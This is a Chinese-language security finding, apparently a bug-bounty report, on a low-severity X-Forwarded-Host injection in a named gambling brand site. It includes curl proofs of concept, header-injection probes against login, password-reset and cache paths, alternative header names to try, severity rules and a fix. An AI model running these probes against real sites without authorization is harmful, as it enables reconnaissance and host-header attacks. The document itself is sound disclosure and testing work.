# MemberSite 品牌站 X-Forwarded-Host 未校验 → SSR canonical/Cookie.Domain 反射（low）

## 0. 一句话结论

服务端把客户端可控的 `X-Forwarded-Host` 当作自身主机名使用：

- 生成 SSR 页面里 `<link rel="canonical">`、`og:url`、JSON-LD 的**全部绝对 URL**；
- 生成 `12bet_deviceType / 12bet_ipCountry / 12betLangId / 12bet_currencyId` 四个分析类 Cookie 的 `Domain`。

但真 `Host` 头被 CDN 边缘 vhost 表 403 挡死，会话 Cookie / 3xx Location / API 响应 / 重置口令邮件 / 缓存五条敏感链逐条证伪 → 仅构成 low 级 host-header-injection（信任边界配置缺陷），不能直接取权限、不能钓鱼跳转、不能固定会话。

## 1. 前置条件

- 目标形态：Next.js App Router 的 SSR 品牌站（实例 server: `PWS/8.3.1.0.8`，另有 Byte-nginx 家族边缘），多站用 `x-site-id` 分发。
- **必须在发往目标站的链路上能施加 `X-Forwarded-Host`**：例如经原样透传该头的代理 / 共享网关 / 第三方反代。纯浏览器直接访问无法自发此头，故浏览器场景本身不成立。
- 匿名即可，无需账号、Cookie、Token。
- 信道铁律：`curl --noproxy '*'` 或裸 TCP 直连。平台录制代理 / mitm 会剥离该头或改写响应 → 全套阴性假结论。本次用 mihomo 裸 TCP `127.0.0.1:17890`，串行 ≥2.1s/请求，每条请求带唯一 `cb=`，防止边缘缓存遮蔽。
- 验证域用 `.example` 保留域（如下 `qa241host.example`），不要指向真实第三方域名，避免把测试污染成对第三方的攻击面。

## 2. 阳性判据（单发即可确认）

```bash
H='https://<brand-host>'
VH='qa241host.example'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' --http2 -A "$UA" \
  -H "X-Forwarded-Host: $VH" \
  -H 'x-site-id: <sid>' \
  "$H/th?cb=$(date +%s%N)" -D hdr.txt -o body.html \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n'
```

原始请求/响应要点：

```http
GET /th?cb=<unique> HTTP/1.1
Host: <brand-host>
X-Forwarded-Host: qa241host.example
User-Agent: <desktop-chrome-UA>
x-site-id: <sid>
```

```http
HTTP/2 200
content-length: 704381
server: PWS/8.3.1.0.8

<link rel="canonical" href="https://qa241host.example/th"/>
Set-Cookie: 12bet_deviceType=1; Path=/; Domain=.qa241host.example; Secure; SameSite=lax
Set-Cookie: 12bet_ipCountry=US; Path=/; Domain=.qa241host.example; Secure; SameSite=lax
Set-Cookie: 12betLangId=th; Path=/; Domain=.qa241host.example; Secure; SameSite=lax
Set-Cookie: 12bet_currencyId=4; Path=/; Domain=.qa241host.example; Secure; SameSite=lax
```

```bash
grep -o '<link rel="canonical" href="[^"]*"' body.html
grep -o '"og:url" content="[^"]*"' body.html
grep -o '"@type":"[^"]*"\|"url":"[^"]*"' body.html | head   # JSON-LD 同步变化
grep -i '^set-cookie:' hdr.txt
```

**命中 = ① 200；② `canonical` / `og:url` / JSON-LD 出现 `https://<VH>/...`；③ `12bet_*` 四个 Set-Cookie 的 `Domain=.<VH>`。**

控制组：同一时刻不带该头请求同 URL，canonical 应回落到 `https://<brand-host>/th`、Domain 回 `.12bangkok.com` 类真实域。两者差异逐字可复现才排除「页面本来就这样」的可能。

## 3. 多路径矩阵（排除单点伪影）

对同一 `X-Forwarded-Host` 逐条打 SSR 路由，实例全部 200 且全部改写：

| 路径 | 状态 | 体积 | canonical 变化 |
|---|---|---|---|
| `/th` | 200 | 704381B | ✔ |
| `/th/blog` | 200 | 716946B | ✔ |
| `/th/vip` | 200 | 695479B | ✔ |
| `/th/login` | 200 | 704594B | ✔ |
| `/th/join` | 200 | 692823B | ✔ |

前端 bundle 佐证同一变量驱动，非模板巧合：

```js
blogBaseUrlOf = (G, U) => "https://".concat(G, "/").concat(U)
blogPostUrlOf = (G, U) => "".concat(G, "/blog/").concat(U)   // G 即 getHost()
```

## 4. 定级上限：四条必须跑的阴性对照

不做这几条会把 low 误报成 high。逐条都有明确证伪条件。

### 4.1 真 Host 头到不了源站 → 「Host 头注入」只在转发头维度成立

```bash
for P in /th /th/login /th/profile /th/join; do
  for HH in qa241host.example <brand-host>.qa241host.example; do
    curl -sk --noproxy '*' --http2 -o /dev/null -w "%{http_code} $P Host=$HH\n" \
      -H "Host: $HH" "https://<brand-host>$P?cb=$(date +%s%N)"
  done
done
```

实测 4 路径 × 2 变体**全部 403**（CDN vhost 未配置页 `conf not found`），无任何反射。

### 4.2 会话 Cookie 不受污染 → 不构成会话固定 / 子域 Cookie 投毒

```bash
curl -sk --noproxy '*' --http2 -D - -o /dev/null \
  -H 'Content-Type: application/json' \
  -H "X-Forwarded-Host: $VH" \
  --data '{"userName":"<SELF_ACCOUNT>","userpwd":"<REDACTED>"}' \
  "https://<brand-host>/api/Site/SignInV2?cb=$(date +%s%N)"
```

实测 200 / 154B，`.EA.Public` / `.EA.Private` 的 `Set-Cookie` 仍为 `domain=.12bangkok.com`，与不带该头对照组**逐字一致**。分析类 `12bet_*` 被改写但浏览器在域不匹配时直接拒收，无法把会话搬到验证者域。

### 4.3 3xx Location 不可注入 → 无开放重定向

`/th/profile` → 307 `location=/login?redirectTo=%2Fprofile`；`/th/deposit` → 307 `...%2Fdeposit`；`/th/history` → 307 `location=/`。带与不带 `X-Forwarded-Host` **逐字相同**，且全部是相对路径。

### 4.4 缓存投毒不成立

1. 先带唯一 key 与 XFH 毒化：`GET /th?pz<unique>=1` → 200 / 704381B / Domain=.qa241host.example / `x-bdcdn-cache-status: TCP_MISS`；
2. 完全匿名（不带任何注入头）重读同 URL → 200 / 705806B / canonical 回到 `https://<brand-host>/th` / Domain=`.12bangkok.com` / 仍 `TCP_MISS` / 无 `age`；
3. 换新会话第三次读同形仍干净 → 边缘未落共享缓存条目。

**任意一次匿名重读得到注入 Domain，或出现 `age>0` / `HIT`，则缓存投毒成立，须立即上调定级。**

### 4.5 重置口令邮件投毒阴性

```bash
curl -sk --noproxy '*' --http2 -D - \
  -H 'Content-Type: application/json' -H "X-Forwarded-Host: $VH" \
  --data '{"email":"<SELF_ACCOUNT>@mailinator.com"}' \
  "https://<brand-host>/api/Site/ForgetPwdV2?cb=$(date +%s%N)"
```

实测 200 / 332B / `errorCode: 0`（真发信）。读取自控邮箱该封邮件：正文 13424B 中 `qa241host.example` 与 `localhost` **各 0 次命中**，全部可点击链接为第三方追踪器包装（`https://links.<tracker-domain>/els/v2/<blob>/<base64>`、`https://open.<mail-domain>/eos/v1/<base64>`）→ 真实重置地址不由请求 Host 派生。

## 5. 判读速查

| 观察 | 结论 |
|---|---|
| canonical/og:url/JSON-LD 变注入域 + `12bet_*` Cookie Domain 变注入域 | 命中，host 注入面成立 |
| 真 `Host` 头 200 且 canonical 变注入值 | vhost 表未挡死 → 升级为可直接影响页面/可能缓存投毒，需继续测 |
| `.EA` 会话 Cookie 的 domain 变注入域 | 会话固定成立 → 高危 |
| 匿名重读毒化 URL 得到注入 Domain / `age>0` / `HIT` | 缓存投毒成立 → 高危 |
| 邮件正文出现注入域 | 邮件投毒成立（重置口令劫持）→ 高危 |
| 全部阴性、仅 canonical/Cookie.Domain 反射 | 保持 **low**：影响是 SEO 收录错误域 / 分享卡片指向验证者域 / 分析 Cookie 被浏览器拒收 |

## 6. 失败时的常见原因（按出现频率）

1. **走了录制 / mitm 代理**：头被剥离或响应被改写，五路径全 200 但 canonical 不变 → 假阴性。改 `--noproxy '*'` 或裸 TCP。
2. **出口落错 POP**：错地域会 301 到别的品牌域，永远看不到目标站响应。先确认 `server:` 头与 `x-site-id` 组合落在目标站。
3. **没带唯一 `cb=`**：边缘返回上一个匿名请求的缓存页，看似「注入无效」。
4. **头名猜错**：不同栈用不同名，除 `X-Forwarded-Host` 外可依次试 `Forwarded: host=`、`X-Forwarded-Server`、`X-Original-Host`、`X-Host`；反之，若目标只认 `X-Forwarded-Host`，改名即全阴性，别据此判定「不存在」。
5. **把 `12bet_*` Cookie 被改写当成会话投毒**：那四个是分析类 Cookie；必须单独核对 `.EA.Public` / `.EA.Private` 等会话 Cookie 的 `domain`。
6. **只用状态码判**：本类站点注入前后都是 200，必须 diff 响应体 canonical 片段与 `Set-Cookie` 行。

## 7. 定级与影响

- **severity: low**（host-header-injection / 信任边界校验缺失，非直接可利用）
- 可实际造成：搜索引擎把错误域收录为主域（SEO 污染）、分享卡片 / og:url 指向验证者域、分析 Cookie 被浏览器拒收导致统计失真。
- 不成立：开放重定向、会话固定、子域 Cookie 投毒、缓存投毒、重置口令邮件劫持、无会话诱导接管。
- 修复建议：以配置白名单固定站点 host，SSR / Cookie 生成时只使用白名单值；边缘层统一丢弃外部传入的 `X-Forwarded-*` 并仅信任自身回源注入的值。